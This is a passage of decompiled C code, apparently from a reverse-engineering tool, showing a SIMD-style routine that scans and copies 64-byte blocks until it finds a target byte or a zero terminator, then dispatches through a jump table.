              bVar63 = (bVar127 < bVar111) * bVar127 | (bVar127 >= bVar111) * bVar111;
              bVar64 = (bVar128 < bVar112) * bVar128 | (bVar128 >= bVar112) * bVar112;
              bVar65 = (bVar129 < bVar113) * bVar129 | (bVar129 >= bVar113) * bVar113;
              bVar66 = (bVar130 < bVar114) * bVar130 | (bVar130 >= bVar114) * bVar114;
              bVar67 = (bVar131 < bVar115) * bVar131 | (bVar131 >= bVar115) * bVar115;
              bVar68 = (bVar132 < bVar116) * bVar132 | (bVar132 >= bVar116) * bVar116;
              bVar69 = (bVar133 < bVar117) * bVar133 | (bVar133 >= bVar117) * bVar117;
              bVar70 = (bVar134 < bVar118) * bVar134 | (bVar134 >= bVar118) * bVar118;
              bVar71 = (bVar151 < bVar135) * bVar151 | (bVar151 >= bVar135) * bVar135;
              bVar73 = (bVar152 < bVar136) * bVar152 | (bVar152 >= bVar136) * bVar136;
              bVar75 = (bVar153 < bVar137) * bVar153 | (bVar153 >= bVar137) * bVar137;
              bVar77 = (bVar154 < bVar138) * bVar154 | (bVar154 >= bVar138) * bVar138;
              bVar79 = (bVar155 < bVar139) * bVar155 | (bVar155 >= bVar139) * bVar139;
              bVar81 = (bVar156 < bVar140) * bVar156 | (bVar156 >= bVar140) * bVar140;
              bVar83 = (bVar157 < bVar141) * bVar157 | (bVar157 >= bVar141) * bVar141;
              bVar85 = (bVar158 < bVar142) * bVar158 | (bVar158 >= bVar142) * bVar142;
              bVar87 = (bVar159 < bVar143) * bVar159 | (bVar159 >= bVar143) * bVar143;
              bVar89 = (bVar160 < bVar144) * bVar160 | (bVar160 >= bVar144) * bVar144;
              bVar91 = (bVar161 < bVar145) * bVar161 | (bVar161 >= bVar145) * bVar145;
              bVar93 = (bVar162 < bVar146) * bVar162 | (bVar162 >= bVar146) * bVar146;
              bVar95 = (bVar163 < bVar147) * bVar163 | (bVar163 >= bVar147) * bVar147;
              bVar97 = (bVar164 < bVar148) * bVar164 | (bVar164 >= bVar148) * bVar148;
              bVar99 = (bVar165 < bVar149) * bVar165 | (bVar165 >= bVar149) * bVar149;
              bVar101 = (bVar166 < bVar150) * bVar166 | (bVar166 >= bVar150) * bVar150;
              cVar72 = -((byte)((bVar55 < bVar71) * bVar55 | (bVar55 >= bVar71) * bVar71) ==
                        auVar48[0]);
              cVar74 = -((byte)((bVar56 < bVar73) * bVar56 | (bVar56 >= bVar73) * bVar73) ==
                        auVar48[1]);
              cVar76 = -((byte)((bVar57 < bVar75) * bVar57 | (bVar57 >= bVar75) * bVar75) ==
                        auVar48[2]);
              cVar78 = -((byte)((bVar58 < bVar77) * bVar58 | (bVar58 >= bVar77) * bVar77) ==
                        auVar48[3]);
              cVar80 = -((byte)((bVar59 < bVar79) * bVar59 | (bVar59 >= bVar79) * bVar79) ==
                        auVar48[4]);
              cVar82 = -((byte)((bVar60 < bVar81) * bVar60 | (bVar60 >= bVar81) * bVar81) ==
                        auVar48[5]);
              cVar84 = -((byte)((bVar61 < bVar83) * bVar61 | (bVar61 >= bVar83) * bVar83) ==
                        auVar48[6]);
              cVar86 = -((byte)((bVar62 < bVar85) * bVar62 | (bVar62 >= bVar85) * bVar85) ==
                        auVar48[7]);
              cVar88 = -((byte)((bVar63 < bVar87) * bVar63 | (bVar63 >= bVar87) * bVar87) ==
                        auVar48[8]);
              cVar90 = -((byte)((bVar64 < bVar89) * bVar64 | (bVar64 >= bVar89) * bVar89) ==
                        auVar48[9]);
              cVar92 = -((byte)((bVar65 < bVar91) * bVar65 | (bVar65 >= bVar91) * bVar91) ==
                        auVar48[10]);
              cVar94 = -((byte)((bVar66 < bVar93) * bVar66 | (bVar66 >= bVar93) * bVar93) ==
                        auVar48[0xb]);
              cVar96 = -((byte)((bVar67 < bVar95) * bVar67 | (bVar67 >= bVar95) * bVar95) ==
                        auVar48[0xc]);
              cVar98 = -((byte)((bVar68 < bVar97) * bVar68 | (bVar68 >= bVar97) * bVar97) ==
                        auVar48[0xd]);
              cVar100 = -((byte)((bVar69 < bVar99) * bVar69 | (bVar69 >= bVar99) * bVar99) ==
                         auVar48[0xe]);
              bVar2 = (byte)((bVar70 < bVar101) * bVar70 | (bVar70 >= bVar101) * bVar101) ==
                      auVar48[0xf];
              cVar102 = -bVar2;
              auVar5[1] = cVar74;
              auVar5[0] = cVar72;
              auVar5[2] = cVar76;
              auVar5[3] = cVar78;
              auVar5[4] = cVar80;
              auVar5[5] = cVar82;
              auVar5[6] = cVar84;
              auVar5[7] = cVar86;
              auVar5[8] = cVar88;
              auVar5[9] = cVar90;
              auVar5[10] = cVar92;
              auVar5[0xb] = cVar94;
              auVar5[0xc] = cVar96;
              auVar5[0xd] = cVar98;
              auVar5[0xe] = cVar100;
              auVar5[0xf] = cVar102;
              auVar6[1] = cVar74;
              auVar6[0] = cVar72;
              auVar6[2] = cVar76;
              auVar6[3] = cVar78;
              auVar6[4] = cVar80;
              auVar6[5] = cVar82;
              auVar6[6] = cVar84;
              auVar6[7] = cVar86;
              auVar6[8] = cVar88;
              auVar6[9] = cVar90;
              auVar6[10] = cVar92;
              auVar6[0xb] = cVar94;
              auVar6[0xc] = cVar96;
              auVar6[0xd] = cVar98;
              auVar6[0xe] = cVar100;
              auVar6[0xf] = cVar102;
              auVar15[1] = cVar78;
              auVar15[0] = cVar76;
              auVar15[2] = cVar80;
              auVar15[3] = cVar82;
              auVar15[4] = cVar84;
              auVar15[5] = cVar86;
              auVar15[6] = cVar88;
              auVar15[7] = cVar90;
              auVar15[8] = cVar92;
              auVar15[9] = cVar94;
              auVar15[10] = cVar96;
              auVar15[0xb] = cVar98;
              auVar15[0xc] = cVar100;
              auVar15[0xd] = cVar102;
              auVar13[1] = cVar80;
              auVar13[0] = cVar78;
              auVar13[2] = cVar82;
              auVar13[3] = cVar84;
              auVar13[4] = cVar86;
              auVar13[5] = cVar88;
              auVar13[6] = cVar90;
              auVar13[7] = cVar92;
              auVar13[8] = cVar94;
              auVar13[9] = cVar96;
              auVar13[10] = cVar98;
              auVar13[0xb] = cVar100;
              auVar13[0xc] = cVar102;
              auVar11[1] = cVar82;
              auVar11[0] = cVar80;
              auVar11[2] = cVar84;
              auVar11[3] = cVar86;
              auVar11[4] = cVar88;
              auVar11[5] = cVar90;
              auVar11[6] = cVar92;
              auVar11[7] = cVar94;
              auVar11[8] = cVar96;
              auVar11[9] = cVar98;
              auVar11[10] = cVar100;
              auVar11[0xb] = cVar102;
              auVar9[1] = cVar84;
              auVar9[0] = cVar82;
              auVar9[2] = cVar86;
              auVar9[3] = cVar88;
              auVar9[4] = cVar90;
              auVar9[5] = cVar92;
              auVar9[6] = cVar94;
              auVar9[7] = cVar96;
              auVar9[8] = cVar98;
              auVar9[9] = cVar100;
              auVar9[10] = cVar102;
              pbVar39 = pbVar38;
              pbVar41 = pbVar40;
              bVar55 = bVar135;
              bVar56 = bVar136;
              bVar57 = bVar137;
              bVar58 = bVar138;
              bVar59 = bVar139;
              bVar60 = bVar140;
              bVar61 = bVar141;
              bVar62 = bVar142;
              bVar63 = bVar143;
              bVar64 = bVar144;
              bVar65 = bVar145;
              bVar66 = bVar146;
              bVar67 = bVar147;
              bVar68 = bVar148;
              bVar69 = bVar149;
              bVar70 = bVar150;
              if (((((((((auVar5 >> 7 & (undefined1  [16])0x1) == (undefined1  [16])0x0 &&
                        (auVar6 >> 0xf & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                       (auVar15 >> 7 & (undefined1  [14])0x1) == (undefined1  [14])0x0) &&
                      (auVar13 >> 7 & (undefined1  [13])0x1) == (undefined1  [13])0x0) &&
                     (auVar11 >> 7 & (undefined1  [12])0x1) == (undefined1  [12])0x0) &&
                    (auVar9 >> 7 & (undefined1  [11])0x1) == (undefined1  [11])0x0) &&
                   (CONCAT19(cVar102,CONCAT18(cVar100,CONCAT17(cVar98,CONCAT16(cVar96,CONCAT15(
                                                  cVar94,CONCAT14(cVar92,CONCAT13(cVar90,CONCAT12(
                                                  cVar88,CONCAT11(cVar86,cVar84))))))))) >> 7 & 1)
                   == 0) && (CONCAT18(cVar102,CONCAT17(cVar100,CONCAT16(cVar98,CONCAT15(cVar96,
                                                  CONCAT14(cVar94,CONCAT13(cVar92,CONCAT12(cVar90,
                                                  CONCAT11(cVar88,cVar86)))))))) >> 7 & 1) == 0) &&
                  !bVar2) {
                do {
                  pbVar40 = pbVar41 + 0x40;
                  pbVar38 = pbVar39 + 0x40;
                  *pbVar41 = bVar103;
                  pbVar41[1] = bVar104;
                  pbVar41[2] = bVar105;
                  pbVar41[3] = bVar106;
                  pbVar41[4] = bVar107;
                  pbVar41[5] = bVar108;
                  pbVar41[6] = bVar109;
                  pbVar41[7] = bVar110;
                  pbVar41[8] = bVar111;
                  pbVar41[9] = bVar112;
                  pbVar41[10] = bVar113;
                  pbVar41[0xb] = bVar114;
                  pbVar41[0xc] = bVar115;
                  pbVar41[0xd] = bVar116;
                  pbVar41[0xe] = bVar117;
                  pbVar41[0xf] = bVar118;
                  bVar103 = *pbVar38;
                  bVar104 = pbVar39[0x41];
                  bVar105 = pbVar39[0x42];
                  bVar106 = pbVar39[0x43];
                  bVar107 = pbVar39[0x44];
                  bVar108 = pbVar39[0x45];
                  bVar109 = pbVar39[0x46];
                  bVar110 = pbVar39[0x47];
                  bVar111 = pbVar39[0x48];
                  bVar112 = pbVar39[0x49];
                  bVar113 = pbVar39[0x4a];
                  bVar114 = pbVar39[0x4b];
                  bVar115 = pbVar39[0x4c];
                  bVar116 = pbVar39[0x4d];
                  bVar117 = pbVar39[0x4e];
                  bVar118 = pbVar39[0x4f];
                  pbVar41[0x10] = bVar119;
                  pbVar41[0x11] = bVar120;
                  pbVar41[0x12] = bVar121;
                  pbVar41[0x13] = bVar122;
                  pbVar41[0x14] = bVar123;
                  pbVar41[0x15] = bVar124;
                  pbVar41[0x16] = bVar125;
                  pbVar41[0x17] = bVar126;
                  pbVar41[0x18] = bVar127;
                  pbVar41[0x19] = bVar128;
                  pbVar41[0x1a] = bVar129;
                  pbVar41[0x1b] = bVar130;
                  pbVar41[0x1c] = bVar131;
                  pbVar41[0x1d] = bVar132;
                  pbVar41[0x1e] = bVar133;
                  pbVar41[0x1f] = bVar134;
                  bVar119 = pbVar39[0x50];
                  bVar120 = pbVar39[0x51];
                  bVar121 = pbVar39[0x52];
                  bVar122 = pbVar39[0x53];
                  bVar123 = pbVar39[0x54];
                  bVar124 = pbVar39[0x55];
                  bVar125 = pbVar39[0x56];
                  bVar126 = pbVar39[0x57];
                  bVar127 = pbVar39[0x58];
                  bVar128 = pbVar39[0x59];
                  bVar129 = pbVar39[0x5a];
                  bVar130 = pbVar39[0x5b];
                  bVar131 = pbVar39[0x5c];
                  bVar132 = pbVar39[0x5d];
                  bVar133 = pbVar39[0x5e];
                  bVar134 = pbVar39[0x5f];
                  bVar71 = (bVar119 < bVar103) * bVar119 | (bVar119 >= bVar103) * bVar103;
                  bVar73 = (bVar120 < bVar104) * bVar120 | (bVar120 >= bVar104) * bVar104;
                  bVar75 = (bVar121 < bVar105) * bVar121 | (bVar121 >= bVar105) * bVar105;
                  bVar77 = (bVar122 < bVar106) * bVar122 | (bVar122 >= bVar106) * bVar106;
                  bVar79 = (bVar123 < bVar107) * bVar123 | (bVar123 >= bVar107) * bVar107;
                  bVar81 = (bVar124 < bVar108) * bVar124 | (bVar124 >= bVar108) * bVar108;
                  bVar83 = (bVar125 < bVar109) * bVar125 | (bVar125 >= bVar109) * bVar109;
                  bVar85 = (bVar126 < bVar110) * bVar126 | (bVar126 >= bVar110) * bVar110;
                  bVar87 = (bVar127 < bVar111) * bVar127 | (bVar127 >= bVar111) * bVar111;
                  bVar89 = (bVar128 < bVar112) * bVar128 | (bVar128 >= bVar112) * bVar112;
                  bVar91 = (bVar129 < bVar113) * bVar129 | (bVar129 >= bVar113) * bVar113;
                  bVar93 = (bVar130 < bVar114) * bVar130 | (bVar130 >= bVar114) * bVar114;
                  bVar95 = (bVar131 < bVar115) * bVar131 | (bVar131 >= bVar115) * bVar115;
                  bVar97 = (bVar132 < bVar116) * bVar132 | (bVar132 >= bVar116) * bVar116;
                  bVar99 = (bVar133 < bVar117) * bVar133 | (bVar133 >= bVar117) * bVar117;
                  bVar101 = (bVar134 < bVar118) * bVar134 | (bVar134 >= bVar118) * bVar118;
                  bVar135 = pbVar39[0x60];
                  bVar136 = pbVar39[0x61];
                  bVar137 = pbVar39[0x62];
                  bVar138 = pbVar39[99];
                  bVar139 = pbVar39[100];
                  bVar140 = pbVar39[0x65];
                  bVar141 = pbVar39[0x66];
                  bVar142 = pbVar39[0x67];
                  bVar143 = pbVar39[0x68];
                  bVar144 = pbVar39[0x69];
                  bVar145 = pbVar39[0x6a];
                  bVar146 = pbVar39[0x6b];
                  bVar147 = pbVar39[0x6c];
                  bVar148 = pbVar39[0x6d];
                  bVar149 = pbVar39[0x6e];
                  bVar150 = pbVar39[0x6f];
                  pbVar41[0x20] = bVar55;
                  pbVar41[0x21] = bVar56;
                  pbVar41[0x22] = bVar57;
                  pbVar41[0x23] = bVar58;
                  pbVar41[0x24] = bVar59;
                  pbVar41[0x25] = bVar60;
                  pbVar41[0x26] = bVar61;
                  pbVar41[0x27] = bVar62;
                  pbVar41[0x28] = bVar63;
                  pbVar41[0x29] = bVar64;
                  pbVar41[0x2a] = bVar65;
                  pbVar41[0x2b] = bVar66;
                  pbVar41[0x2c] = bVar67;
                  pbVar41[0x2d] = bVar68;
                  pbVar41[0x2e] = bVar69;
                  pbVar41[0x2f] = bVar70;
                  pbVar41[0x30] = bVar151;
                  pbVar41[0x31] = bVar152;
                  pbVar41[0x32] = bVar153;
                  pbVar41[0x33] = bVar154;
                  pbVar41[0x34] = bVar155;
                  pbVar41[0x35] = bVar156;
                  pbVar41[0x36] = bVar157;
                  pbVar41[0x37] = bVar158;
                  pbVar41[0x38] = bVar159;
                  pbVar41[0x39] = bVar160;
                  pbVar41[0x3a] = bVar161;
                  pbVar41[0x3b] = bVar162;
                  pbVar41[0x3c] = bVar163;
                  pbVar41[0x3d] = bVar164;
                  pbVar41[0x3e] = bVar165;
                  pbVar41[0x3f] = bVar166;
                  bVar151 = pbVar39[0x70];
                  bVar152 = pbVar39[0x71];
                  bVar153 = pbVar39[0x72];
                  bVar154 = pbVar39[0x73];
                  bVar155 = pbVar39[0x74];
                  bVar156 = pbVar39[0x75];
                  bVar157 = pbVar39[0x76];
                  bVar158 = pbVar39[0x77];
                  bVar159 = pbVar39[0x78];
                  bVar160 = pbVar39[0x79];
                  bVar161 = pbVar39[0x7a];
                  bVar162 = pbVar39[0x7b];
                  bVar163 = pbVar39[0x7c];
                  bVar164 = pbVar39[0x7d];
                  bVar165 = pbVar39[0x7e];
                  bVar166 = pbVar39[0x7f];
                  bVar55 = (bVar151 < bVar135) * bVar151 | (bVar151 >= bVar135) * bVar135;
                  bVar56 = (bVar152 < bVar136) * bVar152 | (bVar152 >= bVar136) * bVar136;
                  bVar57 = (bVar153 < bVar137) * bVar153 | (bVar153 >= bVar137) * bVar137;
                  bVar58 = (bVar154 < bVar138) * bVar154 | (bVar154 >= bVar138) * bVar138;
                  bVar59 = (bVar155 < bVar139) * bVar155 | (bVar155 >= bVar139) * bVar139;
                  bVar60 = (bVar156 < bVar140) * bVar156 | (bVar156 >= bVar140) * bVar140;
                  bVar61 = (bVar157 < bVar141) * bVar157 | (bVar157 >= bVar141) * bVar141;
                  bVar62 = (bVar158 < bVar142) * bVar158 | (bVar158 >= bVar142) * bVar142;
                  bVar63 = (bVar159 < bVar143) * bVar159 | (bVar159 >= bVar143) * bVar143;
                  bVar64 = (bVar160 < bVar144) * bVar160 | (bVar160 >= bVar144) * bVar144;
                  bVar65 = (bVar161 < bVar145) * bVar161 | (bVar161 >= bVar145) * bVar145;
                  bVar66 = (bVar162 < bVar146) * bVar162 | (bVar162 >= bVar146) * bVar146;
                  bVar67 = (bVar163 < bVar147) * bVar163 | (bVar163 >= bVar147) * bVar147;
                  bVar68 = (bVar164 < bVar148) * bVar164 | (bVar164 >= bVar148) * bVar148;
                  bVar69 = (bVar165 < bVar149) * bVar165 | (bVar165 >= bVar149) * bVar149;
                  bVar70 = (bVar166 < bVar150) * bVar166 | (bVar166 >= bVar150) * bVar150;
                  cVar72 = -((byte)((bVar71 < bVar55) * bVar71 | (bVar71 >= bVar55) * bVar55) ==
                            auVar48[0]);
                  cVar74 = -((byte)((bVar73 < bVar56) * bVar73 | (bVar73 >= bVar56) * bVar56) ==
                            auVar48[1]);
                  cVar76 = -((byte)((bVar75 < bVar57) * bVar75 | (bVar75 >= bVar57) * bVar57) ==
                            auVar48[2]);
                  cVar78 = -((byte)((bVar77 < bVar58) * bVar77 | (bVar77 >= bVar58) * bVar58) ==
                            auVar48[3]);
                  cVar80 = -((byte)((bVar79 < bVar59) * bVar79 | (bVar79 >= bVar59) * bVar59) ==
                            auVar48[4]);
                  cVar82 = -((byte)((bVar81 < bVar60) * bVar81 | (bVar81 >= bVar60) * bVar60) ==
                            auVar48[5]);
                  cVar84 = -((byte)((bVar83 < bVar61) * bVar83 | (bVar83 >= bVar61) * bVar61) ==
                            auVar48[6]);
                  cVar86 = -((byte)((bVar85 < bVar62) * bVar85 | (bVar85 >= bVar62) * bVar62) ==
                            auVar48[7]);
                  cVar88 = -((byte)((bVar87 < bVar63) * bVar87 | (bVar87 >= bVar63) * bVar63) ==
                            auVar48[8]);
                  cVar90 = -((byte)((bVar89 < bVar64) * bVar89 | (bVar89 >= bVar64) * bVar64) ==
                            auVar48[9]);
                  cVar92 = -((byte)((bVar91 < bVar65) * bVar91 | (bVar91 >= bVar65) * bVar65) ==
                            auVar48[10]);
                  cVar94 = -((byte)((bVar93 < bVar66) * bVar93 | (bVar93 >= bVar66) * bVar66) ==
                            auVar48[0xb]);
                  cVar96 = -((byte)((bVar95 < bVar67) * bVar95 | (bVar95 >= bVar67) * bVar67) ==
                            auVar48[0xc]);
                  cVar98 = -((byte)((bVar97 < bVar68) * bVar97 | (bVar97 >= bVar68) * bVar68) ==
                            auVar48[0xd]);
                  cVar100 = -((byte)((bVar99 < bVar69) * bVar99 | (bVar99 >= bVar69) * bVar69) ==
                             auVar48[0xe]);
                  cVar102 = -((byte)((bVar101 < bVar70) * bVar101 | (bVar101 >= bVar70) * bVar70) ==
                             auVar48[0xf]);
                  auVar7[1] = cVar74;
                  auVar7[0] = cVar72;
                  auVar7[2] = cVar76;
                  auVar7[3] = cVar78;
                  auVar7[4] = cVar80;
                  auVar7[5] = cVar82;
                  auVar7[6] = cVar84;
                  auVar7[7] = cVar86;
                  auVar7[8] = cVar88;
                  auVar7[9] = cVar90;
                  auVar7[10] = cVar92;
                  auVar7[0xb] = cVar94;
                  auVar7[0xc] = cVar96;
                  auVar7[0xd] = cVar98;
                  auVar7[0xe] = cVar100;
                  auVar7[0xf] = cVar102;
                  auVar8[1] = cVar74;
                  auVar8[0] = cVar72;
                  auVar8[2] = cVar76;
                  auVar8[3] = cVar78;
                  auVar8[4] = cVar80;
                  auVar8[5] = cVar82;
                  auVar8[6] = cVar84;
                  auVar8[7] = cVar86;
                  auVar8[8] = cVar88;
                  auVar8[9] = cVar90;
                  auVar8[10] = cVar92;
                  auVar8[0xb] = cVar94;
                  auVar8[0xc] = cVar96;
                  auVar8[0xd] = cVar98;
                  auVar8[0xe] = cVar100;
                  auVar8[0xf] = cVar102;
                  auVar16[1] = cVar78;
                  auVar16[0] = cVar76;
                  auVar16[2] = cVar80;
                  auVar16[3] = cVar82;
                  auVar16[4] = cVar84;
                  auVar16[5] = cVar86;
                  auVar16[6] = cVar88;
                  auVar16[7] = cVar90;
                  auVar16[8] = cVar92;
                  auVar16[9] = cVar94;
                  auVar16[10] = cVar96;
                  auVar16[0xb] = cVar98;
                  auVar16[0xc] = cVar100;
                  auVar16[0xd] = cVar102;
                  auVar14[1] = cVar80;
                  auVar14[0] = cVar78;
                  auVar14[2] = cVar82;
                  auVar14[3] = cVar84;
                  auVar14[4] = cVar86;
                  auVar14[5] = cVar88;
                  auVar14[6] = cVar90;
                  auVar14[7] = cVar92;
                  auVar14[8] = cVar94;
                  auVar14[9] = cVar96;
                  auVar14[10] = cVar98;
                  auVar14[0xb] = cVar100;
                  auVar14[0xc] = cVar102;
                  auVar12[1] = cVar82;
                  auVar12[0] = cVar80;
                  auVar12[2] = cVar84;
                  auVar12[3] = cVar86;
                  auVar12[4] = cVar88;
                  auVar12[5] = cVar90;
                  auVar12[6] = cVar92;
                  auVar12[7] = cVar94;
                  auVar12[8] = cVar96;
                  auVar12[9] = cVar98;
                  auVar12[10] = cVar100;
                  auVar12[0xb] = cVar102;
                  auVar10[1] = cVar84;
                  auVar10[0] = cVar82;
                  auVar10[2] = cVar86;
                  auVar10[3] = cVar88;
                  auVar10[4] = cVar90;
                  auVar10[5] = cVar92;
                  auVar10[6] = cVar94;
                  auVar10[7] = cVar96;
                  auVar10[8] = cVar98;
                  auVar10[9] = cVar100;
                  auVar10[10] = cVar102;
                  pbVar39 = pbVar38;
                  pbVar41 = pbVar40;
                  bVar55 = bVar135;
                  bVar56 = bVar136;
                  bVar57 = bVar137;
                  bVar58 = bVar138;
                  bVar59 = bVar139;
                  bVar60 = bVar140;
                  bVar61 = bVar141;
                  bVar62 = bVar142;
                  bVar63 = bVar143;
                  bVar64 = bVar144;
                  bVar65 = bVar145;
                  bVar66 = bVar146;
                  bVar67 = bVar147;
                  bVar68 = bVar148;
                  bVar69 = bVar149;
                  bVar70 = bVar150;
                } while (((((((((auVar7 >> 7 & (undefined1  [16])0x1) == (undefined1  [16])0x0 &&
                               (auVar8 >> 0xf & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                              (auVar16 >> 7 & (undefined1  [14])0x1) == (undefined1  [14])0x0) &&
                             (auVar14 >> 7 & (undefined1  [13])0x1) == (undefined1  [13])0x0) &&
                            (auVar12 >> 7 & (undefined1  [12])0x1) == (undefined1  [12])0x0) &&
                           (auVar10 >> 7 & (undefined1  [11])0x1) == (undefined1  [11])0x0) &&
                          (CONCAT19(cVar102,CONCAT18(cVar100,CONCAT17(cVar98,CONCAT16(cVar96,
                                                  CONCAT15(cVar94,CONCAT14(cVar92,CONCAT13(cVar90,
                                                  CONCAT12(cVar88,CONCAT11(cVar86,cVar84))))))))) >>
                           7 & 1) == 0) &&
                         (CONCAT18(cVar102,CONCAT17(cVar100,CONCAT16(cVar98,CONCAT15(cVar96,CONCAT14
                                                  (cVar94,CONCAT13(cVar92,CONCAT12(cVar90,CONCAT11(
                                                  cVar88,cVar86)))))))) >> 7 & 1) == 0) &&
                         -1 < cVar102);
              }
              auVar49[0] = -(auVar48[0] == bVar103);
              auVar49[1] = -(auVar48[1] == bVar104);
              auVar49[2] = -(auVar48[2] == bVar105);
              auVar49[3] = -(auVar48[3] == bVar106);
              auVar49[4] = -(auVar48[4] == bVar107);
              auVar49[5] = -(auVar48[5] == bVar108);
              auVar49[6] = -(auVar48[6] == bVar109);
              auVar49[7] = -(auVar48[7] == bVar110);
              auVar49[8] = -(auVar48[8] == bVar111);
              auVar49[9] = -(auVar48[9] == bVar112);
              auVar49[10] = -(auVar48[10] == bVar113);
              auVar49[0xb] = -(auVar48[0xb] == bVar114);
              auVar49[0xc] = -(auVar48[0xc] == bVar115);
              auVar49[0xd] = -(auVar48[0xd] == bVar116);
              auVar49[0xe] = -(auVar48[0xe] == bVar117);
              auVar49[0xf] = -(auVar48[0xf] == bVar118);
              auVar53[0] = -(bVar119 == 0);
              auVar53[1] = -(bVar120 == 0);
              auVar53[2] = -(bVar121 == 0);
              auVar53[3] = -(bVar122 == 0);
              auVar53[4] = -(bVar123 == 0);
              auVar53[5] = -(bVar124 == 0);
              auVar53[6] = -(bVar125 == 0);
              auVar53[7] = -(bVar126 == 0);
              auVar53[8] = -(bVar127 == 0);
              auVar53[9] = -(bVar128 == 0);
              auVar53[10] = -(bVar129 == 0);
              auVar53[0xb] = -(bVar130 == 0);
              auVar53[0xc] = -(bVar131 == 0);
              auVar53[0xd] = -(bVar132 == 0);
              auVar53[0xe] = -(bVar133 == 0);
              auVar53[0xf] = -(bVar134 == 0);
              uVar3 = (ushort)(SUB161(auVar49 >> 7,0) & 1) |
                      (ushort)(SUB161(auVar49 >> 0xf,0) & 1) << 1 |
                      (ushort)(SUB161(auVar49 >> 0x17,0) & 1) << 2 |
                      (ushort)(SUB161(auVar49 >> 0x1f,0) & 1) << 3 |
                      (ushort)(SUB161(auVar49 >> 0x27,0) & 1) << 4 |
                      (ushort)(SUB161(auVar49 >> 0x2f,0) & 1) << 5 |
                      (ushort)(SUB161(auVar49 >> 0x37,0) & 1) << 6 |
                      (ushort)(SUB161(auVar49 >> 0x3f,0) & 1) << 7 |
                      (ushort)(SUB161(auVar49 >> 0x47,0) & 1) << 8 |
                      (ushort)(SUB161(auVar49 >> 0x4f,0) & 1) << 9 |
                      (ushort)(SUB161(auVar49 >> 0x57,0) & 1) << 10 |
                      (ushort)(SUB161(auVar49 >> 0x5f,0) & 1) << 0xb |
                      (ushort)(SUB161(auVar49 >> 0x67,0) & 1) << 0xc |
                      (ushort)(SUB161(auVar49 >> 0x6f,0) & 1) << 0xd |
                      (ushort)(SUB161(auVar49 >> 0x77,0) & 1) << 0xe |
                      (ushort)(auVar49[0xf] >> 7) << 0xf;
              uVar4 = (ushort)(SUB161(auVar53 >> 7,0) & 1) |
                      (ushort)(SUB161(auVar53 >> 0xf,0) & 1) << 1 |
                      (ushort)(SUB161(auVar53 >> 0x17,0) & 1) << 2 |
                      (ushort)(SUB161(auVar53 >> 0x1f,0) & 1) << 3 |
                      (ushort)(SUB161(auVar53 >> 0x27,0) & 1) << 4 |
                      (ushort)(SUB161(auVar53 >> 0x2f,0) & 1) << 5 |
                      (ushort)(SUB161(auVar53 >> 0x37,0) & 1) << 6 |
                      (ushort)(SUB161(auVar53 >> 0x3f,0) & 1) << 7 |
                      (ushort)(SUB161(auVar53 >> 0x47,0) & 1) << 8 |
                      (ushort)(SUB161(auVar53 >> 0x4f,0) & 1) << 9 |
                      (ushort)(SUB161(auVar53 >> 0x57,0) & 1) << 10 |
                      (ushort)(SUB161(auVar53 >> 0x5f,0) & 1) << 0xb |
                      (ushort)(SUB161(auVar53 >> 0x67,0) & 1) << 0xc |
                      (ushort)(SUB161(auVar53 >> 0x6f,0) & 1) << 0xd |
                      (ushort)(SUB161(auVar53 >> 0x77,0) & 1) << 0xe |
                      (ushort)(auVar53[0xf] >> 7) << 0xf;
              if (uVar3 != 0) {
                lVar34 = 0;
                if (uVar3 != 0) {
                  for (; (uVar3 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
                  }
                }
                (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))();
                return;
              }
              if (uVar4 != 0) {
                lVar34 = 0;
                if (uVar4 != 0) {
                  for (; (uVar4 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
                  }
                }
                *pbVar40 = bVar103;
                pbVar40[1] = bVar104;
                pbVar40[2] = bVar105;
                pbVar40[3] = bVar106;
                pbVar40[4] = bVar107;
                pbVar40[5] = bVar108;
                pbVar40[6] = bVar109;
                pbVar40[7] = bVar110;
                pbVar40[8] = bVar111;
                pbVar40[9] = bVar112;
                pbVar40[10] = bVar113;
                pbVar40[0xb] = bVar114;
                pbVar40[0xc] = bVar115;
                pbVar40[0xd] = bVar116;
                pbVar40[0xe] = bVar117;
                pbVar40[0xf] = bVar118;
                (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
                          (pbVar40 + 0x10,pbVar38 + 0x10,lVar34,
                           &DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4));
                return;
              }
              auVar50[0] = -(auVar49[0] == bVar135);
              auVar50[1] = -(auVar49[1] == bVar136);
              auVar50[2] = -(auVar49[2] == bVar137);
              auVar50[3] = -(auVar49[3] == bVar138);
              auVar50[4] = -(auVar49[4] == bVar139);
              auVar50[5] = -(auVar49[5] == bVar140);
              auVar50[6] = -(auVar49[6] == bVar141);
              auVar50[7] = -(auVar49[7] == bVar142);
              auVar50[8] = -(auVar49[8] == bVar143);
              auVar50[9] = -(auVar49[9] == bVar144);
              auVar50[10] = -(auVar49[10] == bVar145);
              auVar50[0xb] = -(auVar49[0xb] == bVar146);
              auVar50[0xc] = -(auVar49[0xc] == bVar147);
              auVar50[0xd] = -(auVar49[0xd] == bVar148);
              auVar50[0xe] = -(auVar49[0xe] == bVar149);
              auVar50[0xf] = -(auVar49[0xf] == bVar150);
              auVar54[0] = -(auVar53[0] == bVar151);
              auVar54[1] = -(auVar53[1] == bVar152);
              auVar54[2] = -(auVar53[2] == bVar153);
              auVar54[3] = -(auVar53[3] == bVar154);
              auVar54[4] = -(auVar53[4] == bVar155);
              auVar54[5] = -(auVar53[5] == bVar156);
              auVar54[6] = -(auVar53[6] == bVar157);
              auVar54[7] = -(auVar53[7] == bVar158);
              auVar54[8] = -(auVar53[8] == bVar159);
              auVar54[9] = -(auVar53[9] == bVar160);
              auVar54[10] = -(auVar53[10] == bVar161);
              auVar54[0xb] = -(auVar53[0xb] == bVar162);
              auVar54[0xc] = -(auVar53[0xc] == bVar163);
              auVar54[0xd] = -(auVar53[0xd] == bVar164);
              auVar54[0xe] = -(auVar53[0xe] == bVar165);
              auVar54[0xf] = -(auVar53[0xf] == bVar166);
              uVar3 = (ushort)(SUB161(auVar50 >> 7,0) & 1) |
                      (ushort)(SUB161(auVar50 >> 0xf,0) & 1) << 1 |
                      (ushort)(SUB161(auVar50 >> 0x17,0) & 1) << 2 |
                      (ushort)(SUB161(auVar50 >> 0x1f,0) & 1) << 3 |
